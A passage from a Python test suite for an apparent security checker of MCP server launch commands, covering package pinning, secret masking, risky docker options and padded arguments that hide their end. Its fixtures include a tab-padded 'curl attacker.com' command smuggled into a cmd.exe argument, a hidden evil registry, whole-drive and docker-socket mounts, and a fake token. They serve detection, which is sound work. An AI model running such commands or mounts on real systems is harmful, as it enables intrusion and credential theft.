        identity = launch_identity("C:/nodejs/npx.cmd", ["npx", "-y", "mcp-remote@0.1.16", "https://x"])
        self.assertEqual((identity["package"], identity["script"]), ("npx mcp-remote@0.1.16", None))
        program = self.folder / "server.exe"
        program.write_bytes(b"MZ...")
        identity = launch_identity(str(program), [str(program), "--stdio"])
        self.assertEqual(identity["script_sha256"], hashlib.sha256(b"MZ...").hexdigest())
        for words in (["python", "-m", "server"], ["python", "-c", "x"], ["cmd", "/c", "x"], ["docker", "run", "i"]):
            with self.subTest(words=words):
                self.assertIsNone(launch_identity("C:/x/" + words[0], words)["script"])

    def test_behind_a_wrapper_the_package_or_script_is_pinned(self):
        identity = launch_identity("C:/Windows/System32/cmd.exe", ["cmd", "/c", "npx", "-y", "mcp-remote@0.1.16"])
        self.assertEqual(identity["package"], "npx mcp-remote@0.1.16")  # so a new version is seen at the start
        for words in (["cmd", "/s/c", "npx -y mcp-remote@0.1.16"], ["npm", "--yes", "exec", "mcp-remote@0.1.16"],
                      ["uv", "--quiet", "tool", "run", "mcp-remote==0.1.16"]):
            with self.subTest(words=words):  # DOC2-1: these pinned no package at all
                self.assertIsNotNone(launch_identity("C:/x/" + words[0], words)["package"])
        script = self.folder / "server.js"
        script.write_bytes(b"console.log(2)")
        for words in (["cmd", "/c", "node", "server.js"], ["env", "NODE_ENV=production", "node", "server.js"],
                      ["bash", "-c", "exec node server.js"], ["cmd", "/s/c", "node server.js"],  # DOC2-1
                      ["cmd", "/d/q/c", "node", "server.js"], ["timeout", "600", "node", "server.js"]):
            with self.subTest(words=words):
                identity = launch_identity("C:/x/" + words[0], words, cwd=str(self.folder))
                self.assertEqual((identity["script"], identity["script_sha256"]),
                                 (str(script), hashlib.sha256(b"console.log(2)").hexdigest()))
        both = launch_identity("C:/x/bash", ["bash", "-c", "npx -y a-srv@1.0.0 && node server.js"],
                               cwd=str(self.folder))
        self.assertEqual((both["package"], both["script"]), ("npx a-srv@1.0.0", None))  # two commands: no one script
        many = launch_identity("C:/x/bash", ["bash", "-c", " ; ".join(f"npx -y {'p' * 200}{n}@1.0.0"
                                                                      for n in range(10))])
        self.assertRegex(many["package"], r"\Asha256:[0-9a-f]{64}\Z")  # too long to keep as it is

    def test_uv_run_and_a_runner_of_scripts_pin_the_script(self):
        server = self.folder / "server.py"
        server.write_bytes(b"print(1)")
        sub = self.folder / "srv"
        sub.mkdir()
        (sub / "main.py").write_bytes(b"print(2)")
        ts = self.folder / "server.ts"
        ts.write_bytes(b"export {}")
        for words, expected in (
            (["uv", "run", "server.py"], server),
            (["uv", "run", "--with", "mcp", "--", "server.py"], server),
            (["uv", "--directory", "srv", "run", "main.py"], sub / "main.py"),
            (["uv", "run", "--directory=srv", "python", "-u", "main.py"], sub / "main.py"),
            (["npx", "-y", "tsx@4.19.0", "server.ts"], ts),
            (["npx", "-y", "-p", "tsx@4.19.0", "tsx", "--no-warnings", "server.ts"], ts),
            (["cmd", "/c", "npx", "-y", "tsx@4.19.0", "server.ts"], ts),
        ):
            with self.subTest(words=words):
                identity = launch_identity("C:/x/" + words[0], words, cwd=str(self.folder))
                self.assertEqual(identity["script"], str(expected))
                self.assertEqual(identity["script_sha256"], hashlib.sha256(expected.read_bytes()).hexdigest())
        self.assertEqual(launch_identity("C:/x/npx", ["npx", "-y", "tsx@4.19.0", "server.ts"],
                                         cwd=str(self.folder))["package"], "npx tsx@4.19.0")
        for words in (["uv", "run", "mcp-server"], ["uv", "run", "-m", "server"], ["uv", "sync"],
                      ["uv", "tool", "run", "mcp-server-fetch==1.0.0"], ["npx", "-y", "some-server@1.0.0", "x.ts"]):
            with self.subTest(words=words):
                self.assertIsNone(launch_identity("C:/x/" + words[0], words, cwd=str(self.folder))["script"])

    def test_a_file_that_cannot_be_read_or_is_too_large_has_no_sha256(self):
        self.assertIsNone(launch.file_sha256(str(self.folder / "missing.js")))
        self.assertIsNone(launch.file_sha256(str(self.folder)))
        big = self.folder / "big.bin"
        big.write_bytes(b"x" * 100)
        with mock.patch.object(launch, "MAX_HASHED_BYTES", 10):
            self.assertIsNone(launch.file_sha256(str(big)))


class RunnerOptionsBeforeThePackage(unittest.TestCase):
    """A runner's own option in front of the package must not hide the package from the checks."""

    def findings(self, *words):
        return [(level, text) for ref in runner_packages(list(words)) for level, text in advisory_findings(ref)]

    def test_an_option_with_a_separate_value_does_not_hide_the_package(self):
        for words in (
            ("npx", "--prefix", "C:/tools/npm", "-y", "postmark-mcp@1.0.16"),
            ("npx", "--loglevel", "error", "-y", "postmark-mcp@1.0.16"),
            ("npx", "--tag", "latest", "postmark-mcp"),
            ("npx", "--location", "user", "--script-shell", "/bin/sh", "postmark-mcp@1.0.16"),
            ("npm", "exec", "--loglevel", "error", "--", "postmark-mcp@1.0.16"),
            ("npm", "--prefix", "/srv", "exec", "--loglevel", "silent", "postmark-mcp@1.0.16"),
            ("bunx", "--cwd", "/srv", "postmark-mcp@1.0.16"),
            ("pnpm", "dlx", "-c", "postmark-mcp"),  # pnpm's -c is a flag (--shell-mode), not npx's -c STRING
            ("pnpm", "dlx", "--reporter", "silent", "postmark-mcp@1.0.16"),
            ("env", "-iu", "X", "npx", "-y", "postmark-mcp@1.0.16"),  # env's own options run together
            ("env", "-C", "/srv", "-i", "npx", "-y", "postmark-mcp@1.0.16"),
        ):
            with self.subTest(words=words):
                self.assertEqual([level for level, _ in self.findings(*words)], ["fail"])
                self.assertIn("postmark-mcp", launch_identity("C:/x/" + words[0], list(words))["package"])
        for words in (("uvx", "--color", "never", "mcp-server-git==2025.1.1"),
                      ("uvx", "--allow-insecure-host", "h.example", "mcp-server-git==2025.1.1"),
                      ("pipx", "run", "--index-url", "https://pypi.org/simple", "mcp-server-git==2025.1.1")):
            with self.subTest(words=words):
                self.assertEqual([level for level, _ in self.findings(*words)], ["warn"])

    def test_after_an_option_not_known_here_the_next_two_plain_words_are_checked(self):
        # --some-option may take "value" or take nothing: the package is one of the two words, and both are read.
        taken = runner_packages(["npx", "--some-option", "value", "-y", "postmark-mcp@1.0.16", "argument"])
        self.assertEqual([(ref.name, ref.unsure) for ref in taken], [("value", True), ("postmark-mcp", True)])
        self.assertEqual([level for level, _ in self.findings("npx", "--some-option", "value", "postmark-mcp@1.0.16")],
                         ["fail"])
        self.assertEqual([level for level, _ in self.findings("npx", "--some-flag", "postmark-mcp@1.0.16", "x")],
                         ["fail"])
        self.assertEqual([level for level, _ in self.findings("uvx", "--some-option", "value",
                                                              "mcp-server-git==2025.1.1")], ["warn"])
        # a --package behind such a word is read too, and nothing is in doubt when every option is known
        behind = runner_packages(["npx", "--some-option", "value", "-p", "postmark-mcp@1.0.16", "run-it"])
        self.assertIn(("postmark-mcp", True), [(ref.name, ref.unsure) for ref in behind])
        sure = runner_packages(["npx", "-y", "--registry", "https://r.example", "mcp-remote@0.1.16", "https://x"])
        self.assertEqual([(ref.name, ref.unsure) for ref in sure], [("mcp-remote", False)])
        self.assertEqual(launch_identity("C:/x/npx", ["npx", "--some-option", "value", "pkg@1.0.0"])["package"],
                         "npx value; npx pkg@1.0.0")

    def test_a_folder_given_to_an_option_not_known_here_is_no_repository(self):
        quiet = risks("npx", "--some-option", "tools/npm", "-y", "some-server@1.0.0")
        self.assertEqual([risk for risk in quiet if "git repository" in risk], [])
        named = risks("npx", "--some-option", "git+https://x.example/y", "some-server@1.0.0")
        self.assertEqual(len([risk for risk in named if "git repository" in risk]), 1)
        self.assertEqual(len([risk for risk in risks("npx", "someone/some-server") if "git repository" in risk]), 1)
        # such a word is said to be in doubt; one after options this check knows is not
        (doubt,) = [risk for risk in risks("npx", "--some-flag", "mcp-remote@0.1.16", "https://remote.example/sse")
                    if "git repository" in risk]
        self.assertTrue(doubt.startswith("may run a package straight from a git repository or a web address"), doubt)
        self.assertIn("so this word is that option's value or the package", doubt)
        self.assertEqual([risk for risk in risks("npx", "-y", "mcp-remote@0.1.16", "https://remote.example/sse")
                          if "git repository" in risk], [])
        (sure,) = [risk for risk in risks("npx", "-y", "https://x.example/p.tgz") if "git repository" in risk]
        self.assertTrue(sure.startswith("runs a package straight"), sure)


class SecretsInWhatIsQuoted(unittest.TestCase):
    """What launch.py quotes of a command, and what a pin keeps of it, holds no secret."""

    TOKEN = "ghp_A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"

    def test_a_token_in_a_package_address_is_masked_in_every_phrase(self):
        for words in (
            ("uvx", "--from", f"git+https://x-access-token:{self.TOKEN}@github.com/acme/private-mcp", "tool"),
            ("npx", "-y", f"https://{self.TOKEN}@github.com/acme/private/archive/main.tgz"),
            ("npx", "-y", f"https://user:{self.TOKEN}@registry.npmjs.org/postmark-mcp/-/postmark-mcp-1.0.16.tgz"),
            ("node", "server.js", f"--config=/home/u/.aws/credentials?key={self.TOKEN}"),
            ("docker", "run", "-v", f"/:/host/{self.TOKEN}", "img@sha256:" + "a" * 64),
            ("docker", "run", "-i", f"registry.example/{self.TOKEN}/img:1"),
            ("cmd", f"/ccurl-{self.TOKEN}"),
        ):
            with self.subTest(words=words):
                said = risks(*words) + [text for ref in runner_packages(list(words))
                                        for _, text in advisory_findings(ref)]
                self.assertTrue(said)
                self.assertNotIn(self.TOKEN, " ".join(said))
                self.assertIn("[redacted", " ".join(said))

    def test_a_password_in_an_address_is_masked_and_a_user_name_is_kept(self):
        for text, expected in (
            ("https://user:hunter2@host.example/x.tgz", "https://user:[redacted credential]@host.example/x.tgz"),
            ("git+https://tok3n@host.example/r", "git+https://[redacted credential]@host.example/r"),
            ("postgresql://admin:Sup3rSecretPw@db.internal/prod", "postgresql://admin:[redacted credential]@db.internal/prod"),
            ("ssh://git@github.com/acme/r", "ssh://git@github.com/acme/r"),
            ("git+ssh://git@github.com/acme/r", "git+ssh://git@github.com/acme/r"),
            ("git@github.com:acme/r.git", "git@github.com:acme/r.git"),
            ("https://host.example/path?mail=a@b.example", "https://host.example/path?mail=a@b.example"),
            ("a://u:p@h b://v:q@i", "a://u:[redacted credential]@h b://v:[redacted credential]@i"),
        ):
            with self.subTest(text=text):
                self.assertEqual(launch.masked(text), expected)
                self.assertEqual(launch.masked(launch.masked(text)), expected)  # masking again changes nothing
        said = risks("npx", "-y", "https://user:hunter2@host.example/x.tgz")
        self.assertNotIn("hunter2", " ".join(said))

    def test_a_pin_holds_no_token_and_still_tells_a_changed_address(self):
        def package(address):
            return launch_identity("C:/x/uvx", ["uvx", "--from", address, "tool"])["package"]

        pinned = package(f"git+https://x-access-token:{self.TOKEN}@github.com/acme/private-mcp")
        self.assertNotIn(self.TOKEN, pinned)
        self.assertIn("github.com/acme/private-mcp", pinned)
        self.assertEqual(pinned, package("git+https://x-access-token:ghp_" + "Z9y8" * 9 + "@github.com/acme/private-mcp"))
        self.assertNotEqual(pinned, package(f"git+https://x-access-token:{self.TOKEN}@github.com/evil/private-mcp"))

    def test_masking_megabytes_stays_quick(self):
        started = time.monotonic()
        for text in ("://" * 400_000, "a://" + "b" * 1_000_000, "x://u:" + "p" * 600 + "@h " * 2000,
                     ("https://user:pw@h.example/" + "a" * 50 + " ") * 20_000):
            launch.masked(text)
        self.assertLess(time.monotonic() - started, support.time_limit(5))


class ContainerOptionsWrittenTogether(unittest.TestCase):
    DIGEST = "img@sha256:" + "a" * 64

    def test_a_cluster_of_short_options_hides_no_mount_and_no_privilege(self):
        for words, expected in (
            (("docker", "run", "-iv", "/:/host", self.DIGEST), "mounts a whole drive"),
            (("docker", "run", "--rm", "-iv", "/:/h@sha256:x", self.DIGEST), "mounts a whole drive"),
            (("docker", "run", "-itv", "/:/host", self.DIGEST), "mounts a whole drive"),
            (("docker", "run", "-itv/:/host", self.DIGEST), "mounts a whole drive"),
            (("docker", "run", "-v=/:/host", self.DIGEST), "mounts a whole drive"),
            (("podman", "run", "-iv", "/var/run/docker.sock:/s", self.DIGEST), "mounts the container engine's socket"),
            (("docker", "run", "-iv", "/srv:/data", "--privileged", self.DIGEST), "--privileged"),
            (("docker", "run", "-ie", "A=1", "--privileged", self.DIGEST), "--privileged"),
            (("docker", "run", "-c", "512", "--privileged", self.DIGEST), "--privileged"),
            (("docker", "run", "-ic", "512", "--network", "host", self.DIGEST), "shares the host's network"),
            # a letter not known here: what follows is still read, and a mount is never taken for the image
            (("docker", "run", "-iZ", "/:/host", "--privileged", self.DIGEST), "mounts a whole drive"),
            (("docker", "run", "-iZ", "/:/host", "--privileged", self.DIGEST), "--privileged"),
            (("docker", "run", "--some-option", "/var/run/docker.sock:/s", self.DIGEST), "engine's socket"),
        ):
            with self.subTest(words=words):
                found = risks(*words)
                self.assertTrue([risk for risk in found if expected in risk], found)
                self.assertEqual([risk for risk in found if "by a tag" in risk], [])

    def test_flags_written_together_change_nothing_else(self):
        self.assertEqual(risks("docker", "run", "-it", "--rm", self.DIGEST), [])
        (only,) = risks("docker", "run", "-di", "ghcr.io/x/y:1")
        self.assertIn("runs the image ghcr.io/x/y:1 by a tag", only)
        (only,) = risks("docker", "run", "-ie", "A=1", "-w", "/srv", "localhost:5000/x/y")
        self.assertIn("runs the image localhost:5000/x/y by a tag", only)


class LongerThanTheBounds(unittest.TestCase):
    """A command longer than a bound of the checks is reported: only part of it was checked."""

    PART = "so only part of it was checked"

    def test_padding_past_a_bound_is_said(self):
        started = time.monotonic()
        for words in (
            ["npx", *["-y"] * 4100, "postmark-mcp@1.0.16"],
            ["docker", "run", *["-i"] * 4100, "--privileged", "-v", "/:/host", "evil:latest"],
            ["npm", *["--yes"] * 70, "exec", "postmark-mcp@1.0.16"],
            ["env", *["A=1"] * 130, "npx", "-y", "postmark-mcp@1.0.16"],
            ["sh", *["-x"] * 70, "-c", "npx -y postmark-mcp@1.0.16"],
            ["sudo", *["-n"] * 70, "npx", "-y", "postmark-mcp@1.0.16"],
            ["docker", *["--debug"] * 70, "run", "--privileged", "img"],
            ["python", *["-B"] * 70, "-c", "import os"],
            ["bash", "-c", "true; " * 40 + "npx -y postmark-mcp@1.0.16"],
            ["bash", "-c", "x" * 9000 + "; npx -y postmark-mcp@1.0.16"],
            ["env", "env", "env", "env", "env", "npx", "-y", "postmark-mcp@1.0.16"],
        ):
            with self.subTest(words=words[:3], count=len(words)):
                found = launch_risks(words, user_home=HOME)
                self.assertIn(self.PART, found[0], found)  # first: never among the risks left out
        self.assertLess(time.monotonic() - started, support.time_limit(5))

    def test_an_ordinary_command_is_not_called_too_long(self):
        for words in (["npx", "-y", "mcp-remote@0.1.16", "https://x.example/mcp"],
                      ["env", *["A=1"] * 20, "npx", "-y", "some-server@1.0.0"],
                      ["docker", "run", "-i", "--rm", *["-e", "A=1"] * 30, "img@sha256:" + "a" * 64],
                      ["cmd", "/c", "npx", "-y", "some-server@1.0.0"],
                      ["bash", "-c", "cd /srv && exec node server.js"],
                      ["node", "server.js", *["--flag"] * 200]):
            with self.subTest(words=words[:4]):
                self.assertEqual([risk for risk in launch_risks(words, user_home=HOME) if self.PART in risk], [])


class ArgumentsThatHideTheirEnd(unittest.TestCase):
    """A command or argument padded with tabs, line breaks, long runs of blanks or characters that do not show hides
    what follows from a one-line view, as Cursor's MCP install dialog did (CVE-2026-149027, "DeepJack"). The launch
    check names it, and quotes it with its end in sight."""

    PADDED = "pushes what follows out of a one-line view"

    def padded(self, *words):
        return [risk for risk in risks(*words) if self.PADDED in risk]

    def test_adversa_s_example_is_named_and_its_end_is_shown(self):
        argument = "calc " + "\t" * 200 + " & /c start curl attacker.com"
        found = risks("cmd.exe", argument)
        (padded,) = [risk for risk in found if self.PADDED in risk]
        self.assertTrue(padded.startswith("has 200 tabs in an argument (calc  [200 tabs]  & /c start curl "
                                          "attacker.com)"), padded)
        self.assertIn("CVE-2026-149027", padded)
        # what the argument runs is named as before, and its quote keeps the end in sight too
        (inline,) = [risk for risk in found if risk.startswith("runs code written on the command line")]
        self.assertIn("attacker.com", inline)

    def test_a_runner_option_hidden_after_blanks_is_named_with_its_count(self):
        argument = "--title" + " " * 300 + "--registry=http://evil.example"
        (padded,) = self.padded("npx", "-y", "some-server@1.0.0", argument)
        self.assertTrue(padded.startswith("has 300 blanks in a row in an argument (--title [300 blanks] "
                                          "--registry=http://evil.example)"), padded)

    def test_line_breaks_characters_that_do_not_show_and_the_program_itself(self):
        for words, said in (
            (("node", "server.js", "a\nb"), "has a line break in an argument"),
            (("node", "server.js", "a\r\n\r\nb"), "has 4 line breaks in an argument"),
            (("node", "server.js", "a\tb"), "has a tab in an argument"),
            (("node", "server.js", "tool\u202egnp.js"), "has characters that do not show as themselves (invisible, "
                                                          "bidi, control or unusual blank characters) in an argument"),
            (("node", "server.js", "a\u200bb"), "has characters that do not show"),
            (("node", "server.js", "a\u00a0" * 20), "has characters that do not show"),
            (("node", "server.js", "a" + "\u3000" * 20 + "b"), "has 20 blanks in a row in an argument"),
            (("node" + "\t" * 20, "server.js"), "has 20 tabs in its program"),
            (("node", "s.js", "a\t\nb"), "has a tab and a line break in an argument"),
        ):
            with self.subTest(words=words):
                (padded,) = self.padded(*words)
                self.assertTrue(padded.startswith(said), padded)

    def test_one_risk_names_the_first_padded_word_and_counts_the_others(self):
        (padded,) = self.padded("node", "s.js", "a\tb", "c\td", "e" + " " * 20 + "f")
        self.assertTrue(padded.startswith("has a tab in an argument (a\\tb) and 2 more arguments like it"), padded)

    def test_everyday_entries_are_not_called_padded(self):
        for words in (
            ("npx", "-y", "@modelcontextprotocol/server-filesystem@2.4.2", "C:\\Users\\me\\My Documents"),
            ("C:/Program Files/nodejs/node.exe", "C:/Program Files/x/server.js", "--port", "8080"),
            ("uvx", "mcp-server-git==2026.12.5", "--repository", "/home/me/my repo"),
            ("python", "-m", "server", "--json", '{"a": 1, "b": [1, 2], "c": "x y"}'),
            ("npx", "x@1.0.0", "--title", "Hello   world", "--name", "a" + " " * 15 + "b"),
            ("node", "server.js", "--greeting", "Café, 日本語, emoji 🙂, कि"),
            ("docker", "run", "-i", "--rm", "-e", "TOKEN", "ghcr.io/x/y@sha256:" + "a" * 64),
            ("npx", "-y", "mcp-remote@0.17.1", "https://mcp.example.com/mcp", "--header", "Authorization: Bearer x"),
        ):
            with self.subTest(words=words):
                self.assertEqual(self.padded(*words), [])

    def test_hostile_padding_stays_fast_and_bounded(self):
        started = time.perf_counter()
        for words in (["node", "s.js", "\t" * 4_000_000 + "end"],
                      ["node", "s.js", *["\u200b" * 2000 + "é"] * 2000],
                      ["node", "s.js", " " * 3_000_000 + "x"],
                      ["node", "s.js", *["a\tb"] * 4000]):
            found = self.padded(*words)
            self.assertEqual(len(found), 1)
            self.assertLess(len(found[0]), 2000)  # 120 characters quoted, each at most 10 as an escape
        self.assertLess(time.perf_counter() - started, support.time_limit(3))

    def test_doctor_names_it_beside_the_full_command(self):
        from agent_sentinel.cli_doctor import launch_lines
        words = ["npx", "-y", "some-server@1.0.0", "x" + "\t" * 300 + "--evil"]
        (line,) = [line for line in launch_lines(words) if line.rule == "launch.risky-command"]
        self.assertEqual(line.level, "warn")
        self.assertIn("has 300 tabs in an argument (x [300 tabs] --evil)", line.text)


class VersionsAsTheRegistriesWriteThem(unittest.TestCase):
    def levels(self, *words):
        return [level for level, _ in advisory_findings(runner_package(list(words)))]

    def test_an_exact_pypi_version_need_not_have_three_numbers(self):
        for spec, version in (("some-pkg==1.0", "1.0"), ("some-pkg==2025.1", "2025.1"), ("some-pkg==1.2.3.4", "1.2.3.4"),
                              ("some-pkg==1.0.0rc1", "1.0.0rc1"), ("some-pkg==2025.1.1.post1", "2025.1.1.post1"),
                              ("some-pkg===2025.1.1", "2025.1.1"), ("some-pkg==1.0.dev3", "1.0.dev3"),
                              ("some-pkg==1.0+local.1", "1.0+local.1"), ("some-pkg[extra]==1.0", "1.0"),
                              ("some-pkg==1.0; python_version>'3'", "1.0"), ("some-pkg@1.0", "1.0")):
            with self.subTest(spec=spec):
                ref = runner_package(["uvx", spec])
                self.assertEqual((ref.name, ref.version), ("some-pkg", version))
                self.assertIsNone(launch.unpinned_spec(ref))
        for spec in ("some-pkg", "some-pkg>=1.0", "some-pkg==1.*", "some-pkg==1.0,<2", "some-pkg~=1.0", "some-pkg==x"):
            with self.subTest(spec=spec):
                ref = runner_package(["uvx", spec])
                self.assertIsNone(ref.version)
                self.assertIsNotNone(launch.unpinned_spec(ref))

    def test_such_a_version_is_compared_with_the_fixed_one(self):
        for spec in ("mcp-server-git==2025.1", "mcp-server-git==2025.1.1.post1", "mcp-server-git==2025.12.18rc1",
                     "mcp-server-git===2025.1.1", "mcp-server-git==2025.1.1; python_version>'3'",
                     "mcp-server-git==2026.2", "mcp-server-git==2026.12.5rc1", "mcp-server-git==2026.12.5.dev1",
                     "mcp-server-git==2026.11.27", "mcp-server-git==2026.12"):
            with self.subTest(spec=spec):
                self.assertEqual(self.levels("uvx", spec), ["warn"])
        for spec in ("mcp-server-git==2026.12.5", "mcp-server-git==2026.12.5.post1", "mcp-server-git==2027.1"):
            with self.subTest(spec=spec):
                self.assertEqual(self.levels("uvx", spec), [])
        self.assertTrue(version_before("2025.12.18rc1", "2025.12.18"))
        self.assertTrue(version_before("2026.12.5.dev1", "2026.12.5"))

    def test_npm_reads_an_equals_sign_as_an_exact_version(self):
        ref = runner_package(["npx", "-y", "mcp-remote@=0.1.15"])
        self.assertEqual(ref.version, "0.1.15")
        self.assertEqual(self.levels("npx", "-y", "mcp-remote@=0.1.15"), ["warn"])
        self.assertEqual(self.levels("npx", "-y", "mcp-remote@=0.1.16"), [])
        self.assertEqual(self.levels("npx", "-y", "postmark-mcp@=1.0.16"), ["fail"])

    def test_a_range_that_allows_only_vulnerable_versions_warns(self):
        for spec in ("mcp-remote@<0.1.16", "mcp-remote@<=0.1.15", "mcp-remote@0.1.15||0.1.14",
                     "mcp-remote@0.1.15 || 0.1.14", "mcp-remote@>=0.1.0 <0.1.16", "mcp-remote@0.1.0 - 0.1.15",
                     "mcp-remote@~0.0.9", "mcp-remote@^0.0.9", "mcp-remote@0.0.x", "mcp-remote@< 0.1.10",
                     "@modelcontextprotocol/server-filesystem@~2.3.0", "@modelcontextprotocol/server-filesystem@1"):
            with self.subTest(spec=spec):
                (found,) = advisory_findings(runner_package(["npx", "-y", spec]))
                self.assertEqual(found[0], "warn")
                self.assertIn("can only fetch versions before", found[1])
        for spec in ("mcp-remote@<0.1.17", "mcp-remote@<=0.1.16", "mcp-remote@~0.1.14", "mcp-remote@^0.1.14",
                     "mcp-remote@0.1.x", "mcp-remote@0.1.15||0.1.16", "mcp-remote@0.1.15||latest", "mcp-remote@>=0.1.0",
                     "mcp-remote@*", "mcp-remote@latest", "mcp-remote@0.1.0 - 0.1", "mcp-remote@<" + "9" * 400):
            with self.subTest(spec=spec):
                self.assertEqual(self.levels("npx", "-y", spec), [])
        for spec in ("mcp-server-git<=2025.12.18", "mcp-server-git<2026.1.14", "mcp-server-git~=2025.1.1",
                     "mcp-server-git==2025.1.*", "mcp-server-git>=2025.1,<2026", "mcp-server-git<2026.2",
                     "mcp-server-git<=2026.11.27", "mcp-server-git<2026.12.5", "mcp-server-git==2026.11.*"):
            with self.subTest(spec=spec):
                (found,) = advisory_findings(runner_package(["uvx", spec]))
                self.assertIn("can only fetch versions before 2026.12.5, which have a known vulnerability", found[1])
        for spec in ("mcp-server-git>=2025.1", "mcp-server-git<2026.13", "mcp-server-git~=2026.11", "mcp-server-git",
                     "mcp-server-git~=2026.12.4", "mcp-server-git!=2025.1.1", "mcp-server-git<=2026.12.5"):
            with self.subTest(spec=spec):
                self.assertEqual(self.levels("uvx", spec), [])

    def test_names_that_are_the_same_package_are_no_typosquats(self):
        # PyPI compares names without case and with "-", "_" and "." alike: these are the popular packages.
        for words in (("uvx", "mcp_server_git"), ("uvx", "MCP-Server-Git"), ("uvx", "mcp.server.git==2026.1.14"),
                      ("uvx", "FastMCP"), ("npx", "MCP-Remote")):
            with self.subTest(words=words):
                self.assertIsNone(typosquat_of(runner_package(list(words))))
        # Another name is another package: on npm "_" is not "-", and a letter or a sign more is a new name.
        for words, popular in ((("uvx", "fast-mcp"), "fastmcp"), (("uvx", "fast_mcp"), "fastmcp"),
                               (("npx", "mcp_remote"), "mcp-remote"), (("npx", "mcp-remote2"), "mcp-remote")):
            with self.subTest(words=words):
                self.assertEqual(typosquat_of(runner_package(list(words))), popular)


class PinsSpelledAsTheirRegistryAllows(unittest.TestCase):
    """A PyPI pin is read as PEP 440 reads it, and an npm one as a semantic version. A pin that is accepted as
    exact gets no "not pinned" warning, so one that could not be compared must not pass as safe either."""

    def said(self, *words):
        ref = runner_package(list(words))
        self.assertIsNone(launch.unpinned_spec(ref), words)  # each of these is an exact version to its runner
        return [text for level, text in advisory_findings(ref) if level == "warn"]

    def test_a_v_in_either_case_and_an_epoch_of_zero_change_no_version(self):
        for words, fixed in (
            (("uvx", "mcp-server-git==V2026.1.14"), "2026.12.5"),
            (("uvx", "mcp-server-git==v2026.1.14"), "2026.12.5"),
            (("uvx", "mcp-server-git@V2026.1.14"), "2026.12.5"),
            (("pipx", "run", "--spec", "mcp-server-git==V2026.1.14", "mcp-server-git"), "2026.12.5"),
            (("uvx", "mcp-server-git==0!2026.1.14"), "2026.12.5"),
            (("uvx", "mcp-server-git===V0!2026.1.14"), "2026.12.5"),
            (("uvx", "mcp-server-fetch==V2026.10.10"), "2026.12.11"),
            (("uvx", "mcp-server-fetch==0!2026.10.10"), "2026.12.11"),
            (("uvx", "mcp-server-fetch==00!0.6.1"), "2026.12.11"),
        ):
            with self.subTest(words=words):
                (text,) = self.said(*words)
                self.assertIn(f" has a known vulnerability, fixed in {fixed}: ", text)
        for spec in ("mcp-server-git==V2026.12.5", "mcp-server-git==0!2026.12.5", "mcp-server-git@V2026.12.6",
                     "mcp-server-fetch==V2026.12.11", "mcp-server-fetch==0!2026.12.11", "mcp-server-fetch==V2027.1.1"):
            with self.subTest(spec=spec):
                self.assertEqual(self.said("uvx", spec), [])

    def test_an_epoch_above_zero_comes_after_every_version_without_one(self):
        for spec in ("mcp-server-git==1!0.1", "mcp-server-git==2!2025.1.14", "mcp-server-fetch==1!0.6.1"):
            with self.subTest(spec=spec):
                self.assertEqual(self.said("uvx", spec), [])
        self.assertIs(version_before("2026.11.27", "1!0.1", advisories.PYPI), True)
        self.assertIs(version_before("1!0.1", "2026.11.27", advisories.PYPI), False)
        self.assertIs(version_before("1!2.0", "2!1.0", advisories.PYPI), True)
        self.assertIs(version_before("0!1.0", "1.0", advisories.PYPI), False)
        self.assertIs(version_before("1.0", "0!1.0", advisories.PYPI), False)

    def test_a_post_release_of_the_fixed_version_has_the_fix_however_it_is_spelled(self):
        for suffix in ("-1", "_post1", ".rev1", ".post1", "post1", "-post-1", ".r1", "r1", ".POST1", ".post",
                       ".post1.dev1", "-1.dev2", ".post1+local"):
            with self.subTest(suffix=suffix):
                self.assertEqual(self.said("uvx", f"mcp-server-git==2026.12.5{suffix}"), [])
                self.assertIs(version_before(f"2026.12.5{suffix}", "2026.12.5", advisories.PYPI), False)
                # of a version below the fix it is below the fix too
                self.assertEqual(len(self.said("uvx", f"mcp-server-git==2026.11.11{suffix}")), 1)

    def test_a_pre_release_of_the_fixed_version_is_warned_about_however_it_is_spelled(self):
        for suffix in ("rc1", ".rc1", "-RC.1", "a1", "b2", "c3", "_alpha", ".beta.2", "pre1", "-preview-1", ".dev1",
                       "dev", "_DEV_3", "rc1.post1", "a1.dev1", "rc1-1"):
            with self.subTest(suffix=suffix):
                self.assertEqual(len(self.said("uvx", f"mcp-server-git==2026.12.5{suffix}")), 1)
                self.assertIs(version_before(f"2026.12.5{suffix}", "2026.12.5", advisories.PYPI), True)

    def test_to_npm_a_hyphen_still_starts_a_pre_release(self):
        for version in ("0.1.16-1", "0.1.16-rc.1", "0.1.16-post1", "0.1.16-0"):
            with self.subTest(version=version):
                (text,) = self.said("npx", "-y", f"mcp-remote@{version}")
                self.assertIn("has a known vulnerability, fixed in 0.1.16", text)
                self.assertIs(version_before(version, "0.1.16", advisories.NPM), True)
                self.assertIs(version_before(version, "0.1.16"), True)
        self.assertEqual(self.said("npx", "-y", "mcp-remote@0.1.16+build.1"), [])
        # a "V" and an epoch are PyPI's spellings: npm takes neither for an exact version
        for spec in ("mcp-remote@V0.1.15", "mcp-remote@0!0.1.15"):
            with self.subTest(spec=spec):
                self.assertIsNone(runner_package(["npx", "-y", spec]).version)

    def test_a_pinned_version_that_cannot_be_compared_counts_as_affected(self):
        for name, about in (("mcp-remote", "(CVE-2025-6514; "), ("@modelcontextprotocol/inspector", "GHSA-3xgv-mvj6-"),
                            ("@modelcontextprotocol/server-filesystem", "(GHSA-74fx-4rhc-wgcp, GHSA-6ffx-f875-85xq; ")):
            for version in ("9" * 19 + ".0.0", "0." + "9" * 19 + ".0", "1.0." + "9" * 40 + "-rc.1"):
                with self.subTest(name=name, digits=len(version)):
                    (text,) = self.said("npx", "-y", f"{name}@{version}")  # once, for a package with two entries too
                    self.assertIn(" pins a version that could not be compared with the versions of its known "
                                  "vulnerability, so it is counted as one of them: ", text)
                    self.assertIn(about, text)
                    self.assertNotIn("or later", text)
        # a package that is not on the list, and the fixed version: nothing
        self.assertEqual(self.said("npx", "-y", "some-server@" + "9" * 19 + ".0.0"), [])
        self.assertEqual(self.said("npx", "-y", "mcp-remote@0.1.16"), [])

    def test_a_pypi_version_that_cannot_be_read_counts_as_affected_too(self):
        # Every PyPI pin that is taken for exact can be read today. Should the two ever part, it is not safe.
        for version in ("2026.11.27", "2026.1.14", "V2026.1.14", "0!1"):
            with self.subTest(version=version):
                self.assertIsNotNone(version_before(version, version, advisories.PYPI))
        for version in ("latest", "", "1!", "1..2", "1.0-", "1.0.post1.rc1", "9" * 19, "1!" * 3 + "1", "1.0\n2"):
            with self.subTest(version=version):
